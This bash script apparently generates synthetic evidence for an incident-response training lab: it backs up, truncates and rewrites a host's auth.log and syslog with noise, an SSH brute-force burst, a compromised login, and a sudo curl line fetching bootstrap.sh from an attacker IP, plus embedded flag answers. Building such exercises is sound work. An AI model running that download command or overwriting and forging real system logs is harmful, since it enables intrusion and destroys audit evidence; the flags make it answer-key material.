#!/usr/bin/env bash
set -euo pipefail

AUTH="/var/log/auth.log"
SYSLOG="/var/log/syslog"

mkdir -p /opt/oryxyber

# Backup any existing logs (best effort)
cp -f "$AUTH" "${AUTH}.preoryx" 2>/dev/null || true
cp -f "$SYSLOG" "${SYSLOG}.preoryx" 2>/dev/null || true

# Overwrite with deterministic evidence
: > "$AUTH"
: > "$SYSLOG"

# Helper: format timestamp like Debian/Ubuntu logs (e.g., "Feb  5 03:17:21")
fmt_ts() {
  date -u -d "@$1" "+%b %e %H:%M:%S"
}

# Base epoch (UTC) — keep consistent across auth.log and syslog
BASE="$(date -u -d '2026-02-05 02:50:00' +%s)"

HOST="srv01"
ATTACKER_IP="10.10.50.30"
LEGIT_IP="10.10.50.10"

# -------------------------
# 1) Background noise (syslog)
# -------------------------
for i in $(seq 1 18000); do
  ts=$((BASE + i))
  case $((i % 6)) in
    0) msg="systemd[1]: Started Daily apt download activities.";;
    1) msg="CRON[${RANDOM%4000+1000}]: (root) CMD (cd / && run-parts --report /etc/cron.hourly)";;
    2) msg="kernel: [${RANDOM%5000}.${RANDOM%999999}] IPv6: ADDRCONF(NETDEV_CHANGE): eth0: link becomes ready";;
    3) msg="rsyslogd: [origin software=\"rsyslogd\" swVersion=\"8.2302.0\" x-pid=\"537\" x-info=\"https://www.rsyslog.com\"] start";;
    4) msg="sshd[${RANDOM%8000+2000}]: Server listening on 0.0.0.0 port 22.";;
    5) msg="sudo:   user : TTY=pts/0 ; PWD=/home/user ; USER=root ; COMMAND=/usr/bin/apt-get update";;
  esac
  printf "%s %s %s\n" "$(fmt_ts "$ts")" "$HOST" "$msg" >> "$SYSLOG"
done

# -------------------------
# 2) Pre-attack legitimate SSH activity (auth.log)
# -------------------------
for i in $(seq 1 120); do
  ts=$((BASE + 60 + i*7))
  pid=$((3000 + i))
  port=$((42000 + i))
  printf "%s %s sshd[%d]: Accepted publickey for user from %s port %d ssh2\n" \
    "$(fmt_ts "$ts")" "$HOST" "$pid" "$LEGIT_IP" "$port" >> "$AUTH"
  printf "%s %s sshd[%d]: pam_unix(sshd:session): session opened for user user(uid=1001) by (uid=0)\n" \
    "$(fmt_ts "$((ts+1))")" "$HOST" "$pid" >> "$AUTH"
  printf "%s %s sshd[%d]: pam_unix(sshd:session): session closed for user user\n" \
    "$(fmt_ts "$((ts+12))")" "$HOST" "$pid" >> "$AUTH"
done

# -------------------------
# 3) SSH brute force burst (auth.log)
# -------------------------
USERNAMES=("admin" "root" "test" "oracle" "git" "backup" "postgres" "ubuntu" "dev" "jenkins" "pi" "support")
BASE_ATTACK=$((BASE + 1500)) # 03:15 UTC-ish

for i in $(seq 1 6500); do
  ts=$((BASE_ATTACK + i/6))
  pid=$((9000 + (i % 500)))
  port=$((50000 + (i % 15000)))
  u="${USERNAMES[$((i % ${#USERNAMES[@]}))]}"

  if [[ $((i % 17)) -eq 0 ]]; then
    printf "%s %s sshd[%d]: Invalid user %s from %s port %d\n" \
      "$(fmt_ts "$ts")" "$HOST" "$pid" "$u" "$ATTACKER_IP" "$port" >> "$AUTH"
  fi

  # Put the IOC marker once, in-line, so learners can extract it quickly after triage.
  if [[ $i -eq 1337 ]]; then
    printf "%s %s sshd[%d]: Failed password for invalid user %s from %s port %d ssh2 ORYX{IRDA02_SRCIP_10.10.50.30}\n" \
      "$(fmt_ts "$ts")" "$HOST" "$pid" "$u" "$ATTACKER_IP" "$port" >> "$AUTH"
  else
    printf "%s %s sshd[%d]: Failed password for %s %s from %s port %d ssh2\n" \
      "$(fmt_ts "$ts")" "$HOST" "$pid" \
      "$( [[ $((i % 23)) -eq 0 ]] && echo "invalid user" || echo "" )" \
      "$u" "$ATTACKER_IP" "$port" >> "$AUTH"
  fi

  if [[ $((i % 29)) -eq 0 ]]; then
    printf "%s %s sshd[%d]: Connection closed by authenticating user %s %s port %d [preauth]\n" \
      "$(fmt_ts "$ts")" "$HOST" "$pid" \
      "$( [[ $((i % 23)) -eq 0 ]] && echo "invalid user" || echo "" )" \
      "$u" "$port" >> "$AUTH"
  fi
done

# -------------------------
# 4) Successful login + immediate sudo action (auth.log)
# -------------------------
SUCCESS_TS=$((BASE + 1620))   # 03:17:00 UTC
SUCCESS_PID=12001
SUCCESS_PORT=61234

cat >> "$AUTH" <<EOF
$(fmt_ts "$SUCCESS_TS") $HOST sshd[$SUCCESS_PID]: Accepted password for svc_backup from $ATTACKER_IP port $SUCCESS_PORT ssh2 ORYX{IRDA02_USER_svc_backup}
$(fmt_ts "$((SUCCESS_TS+1))") $HOST sshd[$SUCCESS_PID]: pam_unix(sshd:session): session opened for user svc_backup(uid=1101) by (uid=0)
$(fmt_ts "$((SUCCESS_TS+7))") $HOST sudo: svc_backup : TTY=pts/0 ; PWD=/home/svc_backup ; USER=root ; COMMAND=/usr/bin/curl -fsSL http://$ATTACKER_IP/bootstrap.sh -o /tmp/.cache.sh ORYX{IRDA02_POSTAUTH_CURL}
$(fmt_ts "$((SUCCESS_TS+9))") $HOST sudo: pam_unix(sudo:session): session opened for user root(uid=0) by svc_backup(uid=1101)
$(fmt_ts "$((SUCCESS_TS+14))") $HOST sudo: pam_unix(sudo:session): session closed for user root
$(fmt_ts "$((SUCCESS_TS+48))") $HOST sshd[$SUCCESS_PID]: pam_unix(sshd:session): session closed for user svc_backup
EOF

# Extra tail noise to make the file feel like a real host (syslog + auth)
for i in $(seq 1 9000); do
  ts=$((BASE + 2000 + i))
  printf "%s %s systemd[1]: Started Session %d of user %s.\n" "$(fmt_ts "$ts")" "$HOST" "$((800+i))" "user" >> "$SYSLOG"
done

# Ensure perms resemble Debian/Ubuntu defaults
chown root:adm "$AUTH" "$SYSLOG" 2>/dev/null || chown root:root "$AUTH" "$SYSLOG"
chmod 0640 "$AUTH" "$SYSLOG"

# Drop a tiny admin note (not used for scoring)
cat > /opt/oryxyber/evidence_manifest.txt <<'EOF'
IR‑DA‑02 evidence generated:
- /var/log/auth.log (SSH brute force + 1 successful login + sudo action)
- /var/log/syslog (background noise)
EOF
chmod 0644 /opt/oryxyber/evidence_manifest.txt

exit 0
